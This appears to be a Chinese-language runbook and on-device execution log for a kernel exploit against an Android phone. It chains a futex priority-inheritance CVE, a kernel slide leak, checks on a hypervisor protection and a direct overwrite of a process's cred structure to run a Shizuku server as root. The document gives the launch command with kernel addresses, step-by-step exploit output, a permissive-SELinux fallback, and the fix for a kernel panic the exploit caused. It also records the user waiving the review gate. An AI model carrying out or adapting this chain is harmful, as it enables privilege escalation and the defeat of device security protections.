   与 init fork 根服务同路径，高置信但需真机日志确认；失败表现见 §5.2）。
2. 真实 `libselinux.so` 的 `selinux_check_access(untrusted_app→shell, binder, call/transfer)` 返回 0
   （设备 CIL 已证 `allow appdomain appdomain (binder (call transfer))`；失败则 starter exit 10）。
3. 真实 `app_process`/ART/`ShizukuService` 以 uid0 + `u:r:shell:s0` + caps `0xc0` 启动
   （文件模式/策略均已核对；QEMU 用的是 dummy starter，未跑真实 ART）。
4. 设备上 4 字节对齐 `gl_write_zero8(C+4)` 无对齐 fault（arm64 `SCTLR_EL1.A=0`；QEMU 已通过）。

**备选 A2**（若真机发现 Shizuku server 需要写 `/data/local/tmp` 等 shell-owned 目录）：
只做 2 笔 zero8（`C+4` 清 uid+gid，`C+16` 清 sgid+euid），保留 `egid=fsuid=fsgid=2000`；
exec 时 `cap_bprm_set_creds` 令 `fsgid=egid=2000`，`fsuid=euid=0`，binder `sender_euid=0`；
代价是 `is_setid=true → AT_SECURE=1` 且 `getegid()=2000`。当前 A1 依据 APK smali 判定不需要。

**备选 B（不推荐）**：permissive（需确认 HKIP 对 `selinux_enforcing` 写保护；整机安全降级）。

---

## 8. 参考

- 分析报告：`work/diag/shizuku/REPORT-ROUTE-A.md`
- QEMU 证据：`work/diag/shizuku/logs/routeA-qemu-r3.log`、`routeA-qemu-r3.check.out`
  （`routeA-qemu-r2.log` 为首次通过；r1 因 initramfs 丢失设备节点未到 qemu-init，已废弃）
- QEMU 复现：`work/diag/shizuku/build-initramfs.sh`、`run-routeA-qemu.sh`、`check-routeA-log.py`、
  `dummy_starter.c`
- 历史流程：`handoff/RUNBOOK-R9.md`（supervisor/重试/清理/判定）、`handoff/RUNBOOK-R8.md`
  （fresh boot/塑形/预检/capture 细节）
- 设备/内核/策略证据：`notes/REFERENCE-TABLE.md`、`notes/EVIDENCE.md`、`work/ota/Image-hma`
  （反汇编核对见 REPORT §2.1）、`/tmp/device_sepolicy/*.cil`（设备拉取，非仓库内）

---

## 9. 真机执行记录（2026-12-26 18:38–18:53，用户豁免独立审查并授权真机写操作）——成功

- 授权：用户明确「豁免审查，直接开始」（豁免 §0.2 的独立审查门，并授权 §4.1–§4.6 设备写操作）。
- §4.0 只读预检通过：Enforcing、`libshizuku.so` sha `523d9eee…`、旧 `.gl-boot-once` 存在、`/data/local/tmp/gl` 为旧 R9 `c77b8ce2…`、无 `shizuku_server`/旧 gl 进程；本地 `ghostlock-dev-routeA` sha `17670ab5…` 一致。
- 清理 + fresh boot：清 `.gl-boot-once`/proof/日志 → `adb reboot`（`reboot,adb`，`normal:COLDBOOT`）→ 新 boot_id `282e1a52-87e9-495c-9655-ca9d795db4af`，`am kill-all`。
- push：6 个二进制 sha256 全部匹配（gl `17670ab5…`）。
- 只读能力预检：`opathtest same=1 uid=2000`；`streamtest match=1 queue_ok=1`；`waiterprecheck ok=1 affinity_sel main=2/waiter=5/park=4 exact、RLIMIT_NICE 40/40`。
- 塑形：开机 ~3 分钟后 free_p 才升到并稳定在 ~413.5k 页（>390000）→ `r6fill 370000`（pid 8890，free=369996，held=43350，VmRSS 173880）→ `memhold 160000`（pid 8906，free=159923，held=208881，VmRSS 835988）。
- 最终 precheck：`work/tmp/r6-device-precheck-routea.py`（仅把 `EXPECTED_GL_SHA` 换成 Route A 值）→ `work/tmp/routea-precheck-final.out` **RESULT: PASS**（zone DMA free=157780、cma=0、hh=0、F4k=0、mm_struct 36/8、affinity 2/5/4 exact、gl sha `17670ab5…`）。
- 捕获：`work/logs/dev-routea-full-1.raw/.log/.capture.out`，`READY_OK`。
- 启动：2026-12-26T18:47:59+08:00，`GL_STARTER_APK=…/base.apk GL_STARTER_BIN=…/lib/arm64/libshizuku.so setsid ./gl 0xffffffc000000000 0xffffffc080000000`，`LAUNCHED`。
- 结果（`[r9] attempt 1/3 pid=8994 pgid_ok=1 nice=0`，单次 attempt，无重试）：
  - +167s `[ks] MM_LEAKED=0xffffffe92be09500`
  - +334s `r6-post guard=ok`、`WRITE-LANDED`、`SLIDE-CHAIN slide=0xc7ce00000 2MB_aligned=1`、`r6 stream … valid=1`
  - 9 次 walk 全部 `waiter-armed … guard=ok` / `sched_setattr(tid …)=0 … guard=ok` / `walk completed`
  - +335.7s `HKIP-PID0-VERIFY: pid bytes 00000000 rc=0 -> PASS`
  - +336.1s `[route-a] oracle task->cred rc=0 boot_id=40d86029-… cred=0xffffffe92960d840`
  - +337.3s `[route-a] cred zero8 uid+gid=0 sgid+euid=0 egid+fsuid=0`
  - +337.3s `[shizuku] B: cloned child pid=18559`、`starter reaped status=0 exited=1 code=0 signaled=0 sig=0 stage=2 exec_errno=0`
  - +337.4s `B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=4 gate_errno=0`、`PROOF: MARK_UID0 uid=0 euid=0 pid=9915`、child status `Uid: 0 0 2000 0` / `Gid: 0 0 0 2000` / `CapEff=0` / `CapBnd=00000000000000c0`
  - +337.8s `CLEANUP(bootid-restore): boot_id data -> 0xffffffe92be08700 rc=0; parking for ever`
  - 禁止项计数 0（无 ABORT/PAIR-REUSE/CHAIN-FAIL/panic/escalation）。
- 只读取证（`work/logs/dev-routea-full-1.forensics.txt`）：
  - `gl-shizuku.log`：`info: starter begin` → `info: shizuku_server pid is 18560` → `info: shizuku_starter exit with 0`（含非致命 `warn: can't switch cgroup`）
  - `ps`：`shizuku_server` pid 18560 属主 root，ppid 8993；`moe.shizuku.privileged.api` pid 18577 被拉起
  - `/proc/18560/status`：`Uid: 0 0 0 0`、`Gid: 0 0 0 0`、`CapEff: 0`、`CapBnd: 00000000000000c0`；`/proc/18560/attr/current` = `u:r:shell:s0`
  - `/data/local/tmp/proof-uid0.txt` = `MARK_UID0 uid=0 euid=0 pid=9915`（root:shell，32B）；`.gl-boot-once`（18:52）、`gl-shizuku.log`（18:52）保留
  - `getenforce` 仍 `Enforcing`；uptime 连续、`btime=1798281519`、`persist.sys.boot.reason.history` 首项仍为本次 `reboot,adb,1798281523` → 无 panic/重启
  - logcat：`Shizuku: start_server` → `child` → `exec app_process`；`Service: send binder to user app moe.shizuku.privileged.api in user 0`（2 次）
  - AVC：均为非关键拒绝（shizuku_server 读 `device_config_runtime_native_boot_prop`/`proc_cmdline`、写 `dalvikcache_data_file` arm64 目录；starter 写 `cgroup.procs`），不影响成功；无 `apk_data_file`/`zygote_exec` 关键拒绝
  - 说明：`/proc/sys/kernel/random/boot_id` 现在读到 `00000000-0000-0000-6823-46888cffffff` 属 Route A 的 C4 设计（`gl_park_safe` 把 boot_id data 指到自有 0x2000 对象 `g_gl_page.base+0x700`，源码注释 "boot_id then reads those bytes, which is harmless"），并非异常；内核未重启（uptime/btime/boot history 正常）。
- 成功即停：只停 host capture（pid 212291），设备侧未 kill supervisor/attempt/B/memhold/r6fill、未 reboot、未清 `.gl-boot-once`、未同 boot 重跑。
- 产物：`work/logs/dev-routea-full-1.raw`、`.log`、`.capture.out`、`.capture.pid`、`.forensics.txt`；`work/tmp/routea-precheck-final.out`。

---

## 8. 上次成功后的 ~15 分钟 kernel panic：根因与修复（2026-12-27 增补）

2026-12-26 18:47:59 的 Route A 真机成功（§9）约 15 分钟后（uptime 1754.09 s）
`kernel_panic,fatal_exception`（dropbox `/tmp/dropbox_dump.txt`）：

- 崩溃线程 `glown`（slot 0 的 O 线程，pid 18544）在
  `futex_lock_pi → rt_mutex_cleanup_proxy_lock → remove_waiter → rt_mutex_adjust_prio_chain+0x1e4
  (ldaxr w8,[x25])` 访问非法地址（`x25=0x77815b8780`）；同时 CPU0
  `suspend@1.0-ser` 在 `pm_suspend → freeze_processes → try_to_freeze_tasks → freeze_task`。
- 根因：suspend freezer 的 `fake_signal_wake_up()` **无条件置 `TIF_SIGPENDING`** 唤醒 O 的
  `FUTEX_LOCK_PI(g_inner)`（阻塞信号屏蔽无效）→ `-EINTR` → cleanup `remove_waiter(inner)`；
  inner 的 owner 是同 slot 的 W（`glwait`），W 的 `pi_blocked_on` 仍指向其内核栈上的伪造
  waiter（CVE 残留），15 分钟用户态自旋后该栈槽被 EL0 异常帧覆盖 → chain walk fault。
- 修复（sink-lock，见 `work/diag/shizuku/src/glstage.c` `gl_waiter_park()` 与
  `REPORT-ROUTE-A.md` §8）：main 的 `sched_setattr` walk 完成后置 `walk_done`，W 调一次
  `FUTEX_LOCK_PI(g_target)`（O 阻塞于 inner、inner owner W → 死锁 -EDEADLK），内核在 W 自己
  上下文清 `W->pi_blocked_on = NULL`；`gl_owner` 另全屏蔽信号（挡普通信号，纵深防御）。
- QEMU 预演：`logs/routeA-qemu-r4.log` → `RESULT: PASS`，9 次 `[gl] W sink-lock(target)=-1 e=35`。
- **执行时注意**：本次新二进制 `cb503baf…` 尚未经两名独立审查 ACCEPT（§0.2），且上次用户豁免
  只覆盖 12-26 的执行；再次上真机前需重新确认授权。成功判据不变（§5.1），**另外**须在成功后
  继续观察 ≥20 分钟（跨一次自动 suspend/灭屏；可用 `uptime`、`boot_id`、
  `persist.sys.boot.reason.history` 核对），确认无 panic 才可停。
